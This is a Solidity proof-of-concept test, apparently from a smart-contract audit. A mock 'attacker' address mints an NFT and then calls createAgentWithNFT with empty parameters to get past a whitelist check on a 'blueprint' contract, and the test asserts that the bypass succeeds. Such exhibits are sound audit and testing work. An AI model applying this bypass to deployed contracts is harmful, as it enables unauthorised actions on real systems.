// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        address attacker = address(0xBEEF);
        nft.mint(attacker, 1);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("empty-params-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "",
            address(0),
            "",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentEmptyParams", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
